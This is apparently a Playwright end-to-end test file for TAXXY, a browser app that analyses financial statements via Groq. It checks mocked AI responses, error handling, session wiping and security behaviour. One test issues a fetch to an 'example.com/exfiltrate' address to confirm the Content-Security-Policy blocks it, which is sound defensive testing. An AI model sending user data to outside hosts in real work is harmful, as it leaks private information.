// Browser verification of the GitHub Pages build (_site/), served under a /taxxyfinint/ sub-path
// like github.io. Groq and Gemini endpoints are intercepted (no real AI calls, no keys).
// Run: node scripts/build-pages.mjs && node test/e2e/pages.e2e.mjs

import { createServer } from "node:http";
import { readFileSync, existsSync } from "node:fs";
import { join, dirname, extname } from "node:path";
import { fileURLToPath } from "node:url";
import { createRequire } from "node:module";
import assert from "node:assert/strict";
import { Buffer } from "node:buffer";

const require = createRequire(import.meta.url);
const { chromium } = require(process.env.PLAYWRIGHT_MODULE ?? "playwright");
const root = join(dirname(fileURLToPath(import.meta.url)), "..", "..");
const site = join(root, "_site");
const TYPES = { ".html": "text/html", ".js": "text/javascript", ".css": "text/css", ".svg": "image/svg+xml", ".ico": "image/x-icon", ".txt": "text/plain" };
// Static server with no special headers, like GitHub Pages (CSP comes from the <meta> tag).
const server = createServer((req, res) => {
  const p = (req.url ?? "/").split("?")[0].replace(/^\/taxxyfinint/, "") || "/";
  const file = join(site, p === "/" ? "index.html" : p);
  if (!file.startsWith(site) || !existsSync(file)) return res.writeHead(404).end("nf");
  res.writeHead(200, { "content-type": TYPES[extname(file)] ?? "application/octet-stream" }).end(readFileSync(file));
}).listen(8795);
const BASE = "http://localhost:8795/taxxyfinint/";

const results = [];
const step = async (name, fn) => {
  try {
    const note = await fn();
    results.push({ name, ok: true });
    console.log(`✔ ${name}${note ? ` — ${note}` : ""}`);
  } catch (e) {
    results.push({ name, ok: false });
    console.log(`✖ ${name}\n   ${String(e?.stack ?? e).split("\n").slice(0, 3).join("\n   ")}`);
  }
};

// ---- fake providers, switchable per test
let groqMode = "ok";
const groqCalls = [];
const groqAuth = [];
const analysisFor = (ref, quote, value) =>
  JSON.stringify({ doc_type: "Statement", summary: "Synthetic test.", fields: [{ category: "totals", label: "Closing balance", value, origin: "document", confidence: 0.9, source_ref: ref, quote, formula: null, note: null }], not_found: [], transcription: [] });
async function routeProviders(ctx) {
  await ctx.route("https://api.groq.com/**", async (route) => {
    const body = JSON.parse(route.request().postData() ?? "{}");
    groqCalls.push(body);
    groqAuth.push(route.request().headers()["authorization"] ?? null);
    if (groqMode === "401") return route.fulfill({ status: 401, contentType: "application/json", body: JSON.stringify({ error: { message: "Invalid API Key" } }) });
    if (groqMode === "429") return route.fulfill({ status: 429, contentType: "application/json", body: JSON.stringify({ error: { message: "Rate limit reached for model" } }) });
    if (groqMode === "block") return route.abort("blockedbyclient");
    if (body.stream) {
      return route.fulfill({ status: 200, contentType: "text/event-stream", body: 'data: {"choices":[{"delta":{"content":"**Balances**\\n\\n| Item | Amount |\\n|---|---|\\n| Closing balance | $8,966.11 |\\n\\n*Interpretation*: The closing balance is 8966.11 "}}]}\n\ndata: {"choices":[{"delta":{"content":"[A1]."}}]}\n\ndata: [DONE]\n\n' });
    }
    if (body.tools && JSON.stringify(body.messages).includes("Question:")) {
      return route.fulfill({ status: 200, contentType: "application/json", body: JSON.stringify({ choices: [{ message: { content: "**Google** announced new AI features this week.【0†L1-L3】\n\n- Alphabet shares rose", executed_tools: [{ output: "【0†Google unveils new AI features†example.com】\nURL: https://news.example/google-ai\nStory text" }] } }] }) });
    }
    if (body.tools) {
      return route.fulfill({ status: 200, contentType: "application/json", body: JSON.stringify({ choices: [{ message: { content: "- Summary point", executed_tools: [{ search_results: { results: [{ title: "Reconciliation guide", url: "https://example.org/guide", content: "How to reconcile.", published_date: "2026-11-30" }] } }] } }] }) });
    }
    const ref = (/\[([A-Z]1)\]/.exec(JSON.stringify(body.messages)) ?? [, "A1"])[1];
    return route.fulfill({ status: 200, contentType: "application/json", body: JSON.stringify({ choices: [{ message: { content: analysisFor(ref, "Description=Closing balance | Amount= | Balance=8966.11", "8966.11") } }] }) });
  });
  await ctx.route("https://generativelanguage.googleapis.com/**", (route) => route.fulfill({ status: 500, body: "{}" }));
}

const browser = await chromium.launch({ executablePath: process.env.CHROME_PATH ?? "/usr/bin/google-chrome", args: ["--no-sandbox", "--disable-background-networking"] });
const ctx = await browser.newContext({ viewport: { width: 1280, height: 900 }, acceptDownloads: true });
await routeProviders(ctx);
const page = await ctx.newPage();
const consoleErrors = [];
page.on("console", (m) => m.type() === "error" && consoleErrors.push(m.text()));
page.on("pageerror", (e) => consoleErrors.push(String(e)));
page.on("dialog", (d) => d.accept());

const start = async (p = page) => {
  await p.goto(BASE);
  await p.getByLabel(/I understand how this session works/).check();
  await p.getByRole("button", { name: "Start a session" }).click();
  await p.getByRole("button", { name: "End session and delete data" }).waitFor();
};
const setGroqKey = async (p = page, key = "gsk_test") => {
  await p.getByRole("button", { name: "Settings" }).first().click();
  await p.getByLabel(/Groq API key/).fill(key);
  await p.getByRole("button", { name: "Save for this tab" }).click();
};

await step("serves under a GitHub Pages sub-path with a CSP meta tag; no storage, no cookies", async () => {
  await page.goto(BASE);
  const csp = await page.locator('meta[http-equiv="Content-Security-Policy"]').getAttribute("content");
  assert.match(csp, /connect-src https:\/\/api\.groq\.com https:\/\/generativelanguage\.googleapis\.com/);
  const blocked = await page.evaluate(async () => {
    try {
      await fetch("https://example.com/exfiltrate");
      return false;
    } catch {
      return true;
    }
  });
  assert.equal(blocked, true, "CSP blocks requests to other hosts");
  const unlabeled = await page.evaluate(() => [...document.querySelectorAll("input, select, textarea")].filter((el) => !(el.labels && el.labels.length)).length);
  assert.equal(unlabeled, 0);
});

await step("no key: sample shows labelled precomputed result; own upload shows a 'needs Groq key' error with Open settings", async () => {
  await start();
  await page.getByRole("button", { name: /maple-bank-statement-oct\.csv/ }).click();
  await page.getByText("Precomputed", { exact: true }).waitFor();
  await page.locator("#file").setInputFiles({ name: "mine.csv", mimeType: "text/csv", buffer: readFileSync(join(root, "samples/maple-bank-statement-oct.csv")) });
  await page.getByRole("button", { name: /mine\.csv/ }).click();
  const alert = page.getByRole("alert").filter({ hasText: "Add a free Groq key" });
  await alert.waitFor();
  await alert.getByRole("button", { name: "Open settings" }).waitFor();
  assert.equal(groqCalls.length, 0);
});

await step("after adding a key, Retry analyses the upload live with Groq; citation opens the source", async () => {
  await setGroqKey();
  await page.getByRole("button", { name: /mine\.csv/ }).click();
  await page.getByRole("button", { name: "Retry" }).click();
  await page.getByText(/Live analysis by Groq/).waitFor();
  await page.getByText("Found in document text").first().waitFor();
  assert.equal(groqCalls.at(-1).model, "openai/gpt-oss-120b");
});

await step("invalid key (401): specific message, provider detail and reference under Details, Retry + Open settings", async () => {
  groqMode = "401";
  await page.locator("#file").setInputFiles({ name: "second.txt", mimeType: "text/plain", buffer: Buffer.from("Total: $5.00\n") });
  await page.getByRole("button", { name: /second\.txt/ }).click();
  const box = page.getByRole("alert").filter({ hasText: "rejected the API key" });
  await box.waitFor();
  await box.getByText("Details").click();
  await box.getByText("Message from the service: Invalid API Key").waitFor();
  await box.getByText(/Error code: provider_auth · Reference: [A-Z0-9]{6}/).waitFor();
  assert.ok(await box.getByRole("button", { name: "Retry" }).isVisible());
  assert.ok(await box.getByRole("button", { name: "Open settings" }).isVisible());
});

await step("blocked request (network/CORS) and rate limit each get their own message; side list shows the failure", async () => {
  groqMode = "block";
  await page.getByRole("button", { name: "Retry" }).click();
  await page.getByRole("alert").filter({ hasText: "Couldn't reach Groq" }).waitFor();
  groqMode = "429";
  await page.getByRole("button", { name: "Retry" }).click();
  await page.getByRole("alert").filter({ hasText: "free-tier limit reached" }).waitFor();
  await page.locator("#side").getByText(/Failed — Groq free-tier limit reached/).waitFor();
  groqMode = "ok";
});

await step("ask: streamed Groq answer with a working citation; a chat failure shows an error with Retry", async () => {
  await page.getByRole("button", { name: /mine\.csv/ }).click();
  await page.getByRole("tab", { name: "Ask" }).click();
  await page.getByText(/questions go to Groq only/).waitFor();
  await page.getByLabel("Your question").fill("What is the closing balance?");
  await page.getByRole("button", { name: "Ask", exact: true }).click();
  await page.getByText(/Live answer by Groq/).waitFor();
  // Markdown in answers renders as a real table, bold and italics (no raw | or ** left).
  const answer = page.locator(".msg.assistant").first();
  await answer.locator("table.md-table td.value", { hasText: "$8,966.11" }).waitFor();
  assert.equal(await answer.locator("strong", { hasText: "Balances" }).count(), 1);
  assert.equal(await answer.locator("em", { hasText: "Interpretation" }).count(), 1);
  assert.ok(!(await answer.innerText()).includes("|"));
  await page.locator(".msg.assistant .cite").first().click();
  await page.getByRole("dialog").getByText("Text read by TAXXY from the file").waitFor();
  await page.keyboard.press("Escape");
  groqMode = "429";
  await page.getByLabel("Your question").fill("Again?");
  await page.getByRole("button", { name: "Ask", exact: true }).click();
  const box = page.getByRole("alert").filter({ hasText: "free-tier limit reached" });
  await box.waitFor();
  groqMode = "ok";
  await box.getByRole("button", { name: "Retry" }).click();
  await page.getByText(/Live answer by Groq/).nth(1).waitFor();
});

await step("web search: private topic blocked before sending; confirmed topic returns dated links", async () => {
  await page.getByRole("tab", { name: "Web & news" }).click();
  const before = groqCalls.length;
  await page.getByLabel("Topic to search").fill("maple-bank-statement-oct explained");
  await page.getByRole("button", { name: "Review and search" }).click();
  await page.getByRole("button", { name: "Search", exact: true }).click();
  await page.getByText("This topic looks like it contains private details:").waitFor();
  assert.equal(groqCalls.length, before);
  await page.getByLabel("Topic to search").fill("bank statement reconciliation basics");
  await page.getByRole("button", { name: "Review and search" }).click();
  await page.getByRole("button", { name: "Search", exact: true }).click();
  await page.getByRole("link", { name: "Reconciliation guide" }).waitFor();
  await page.getByText("example.org · 2026-11-30").waitFor();
});

await step("Ask anything with the visitor's key: Groq browser_search, answer with sources, no relay", async () => {
  await page.getByRole("button", { name: /Ask anything/ }).click();
  await page.getByLabel("Your question").fill("What's the latest news on Google?");
  await page.getByRole("button", { name: "Ask", exact: true }).click();
  await page.getByText("announced new AI features").waitFor();
  assert.ok(!(await page.locator(".search-result.answer").first().innerText()).includes("【"));
  await page.getByText("1 source").click();
  await page.getByRole("link", { name: "Google unveils new AI features" }).waitFor();
  const call = groqCalls.at(-1);
  assert.equal(call.model, "openai/gpt-oss-120b");
  assert.deepEqual(call.tools, [{ type: "browser_search" }]);
  assert.equal(groqAuth.at(-1), "Bearer gsk_test");
  await page.getByRole("button", { name: /mine\.csv/ }).click();
});

await step("export downloads from memory", async () => {
  await page.getByRole("tab", { name: "Export" }).click();
  const [dl] = await Promise.all([page.waitForEvent("download"), page.getByRole("button", { name: "Download Excel (.xlsx)" }).click()]);
  assert.match(dl.suggestedFilename(), /^taxxy-report-\d{12}\.xlsx$/);
});

await step("offline banner appears and clears; unexpected script errors show a friendly global banner", async () => {
  await ctx.setOffline(true);
  await page.getByText(/You're offline/).first().waitFor();
  await ctx.setOffline(false);
  await page.locator("#offline").waitFor({ state: "hidden" });
  await page.evaluate(() => setTimeout(() => {
    throw new Error("simulated bug");
  }));
  const g = page.locator("#global-error");
  await g.getByText("Something went wrong").waitFor();
  await g.getByRole("button", { name: "Dismiss" }).click();
  await g.waitFor({ state: "hidden" });
  consoleErrors.length = 0; // the simulated bug is expected
});

await step("no data in storage; End session wipes memory and explains provider retention", async () => {
  const s = await page.evaluate(() => [localStorage.length, sessionStorage.length, document.cookie]);
  assert.deepEqual(s, [0, 0, ""]);
  await page.getByRole("button", { name: "End session and delete data" }).click();
  await page.getByRole("dialog").getByRole("button", { name: "End session and delete data" }).click();
  await page.getByRole("heading", { name: "Session ended" }).waitFor();
  await page.getByText(/already sent to Groq or Google are handled under that provider/).waitFor();
  assert.equal(await page.getByText("mine.csv").count(), 0);
});

await step("reload and a new tab never restore the session", async () => {
  await start();
  await page.getByRole("button", { name: /maple-bank-statement-oct\.csv/ }).click();
  await page.getByRole("cell", { name: "Opening balance" }).waitFor();
  const other = await ctx.newPage();
  await other.goto(page.url());
  assert.equal(await other.getByRole("cell", { name: "Opening balance" }).count(), 0);
  await other.close();
  await page.reload();
  await page.getByText("Before you start").waitFor();
  assert.equal(await page.getByRole("cell", { name: "Opening balance" }).count(), 0);
});

await step("idle timeout (fake clock): warning at 2 minutes, then automatic end after 15 minutes", async () => {
  const p = await ctx.newPage();
  await p.clock.install();
  await start(p);
  await p.getByRole("button", { name: /maple-bank-statement-oct\.csv/ }).click();
  await p.getByRole("cell", { name: "Opening balance" }).waitFor();
  await p.clock.fastForward("13:30");
  await p.getByText(/Your session will end in/).waitFor();
  await p.clock.fastForward("02:00");
  await p.getByText("The session ended after 15 minutes without activity.").waitFor();
  assert.equal(await p.getByRole("cell", { name: "Opening balance" }).count(), 0);
  await p.close();
});

await step("refuses to run inside another site's frame", async () => {
  const p = await ctx.newPage();
  await p.setContent(`<iframe src="${BASE}" width="600" height="400"></iframe>`);
  const frame = p.frames()[1];
  await frame.waitForLoadState();
  await frame.getByText("TAXXY can't run inside another website").waitFor();
  await p.close();
});

await step("mobile (390×844): no horizontal scroll, settings and end controls reachable", async () => {
  const m = await ctx.newPage();
  await m.setViewportSize({ width: 390, height: 844 });
  await start(m);
  await m.getByRole("button", { name: /maple-bank-statement-oct\.csv/ }).click();
  await m.getByRole("cell", { name: "Opening balance" }).waitFor();
  const over = await m.evaluate(() => {
    const w = window.innerWidth;
    return [...document.querySelectorAll("body *")].filter((el) => el.getBoundingClientRect().right > w + 1).slice(0, 5).map((el) => `${el.tagName}.${el.className}#${el.id} ${Math.round(el.getBoundingClientRect().right)}`);
  });
  assert.deepEqual(over, [], "overflow: " + JSON.stringify(over));
  assert.ok(await m.getByRole("button", { name: "End session and delete data" }).isVisible());
  assert.ok(await m.getByRole("button", { name: "Settings" }).first().isVisible());
  await m.close();
});

await step("no unexpected console errors or CSP violations", async () => {
  const bad = consoleErrors.filter((e) => !/status of (401|429|500)|ERR_BLOCKED_BY_CLIENT|ERR_INTERNET_DISCONNECTED|ERR_FAILED|exfiltrate|example\.com/.test(e));
  assert.deepEqual(bad, [], JSON.stringify(bad));
});

await browser.close();
server.close();
const failed = results.filter((r) => !r.ok).length;
console.log(JSON.stringify({ passed: results.length - failed, failed }));
process.exit(failed ? 1 : 0);
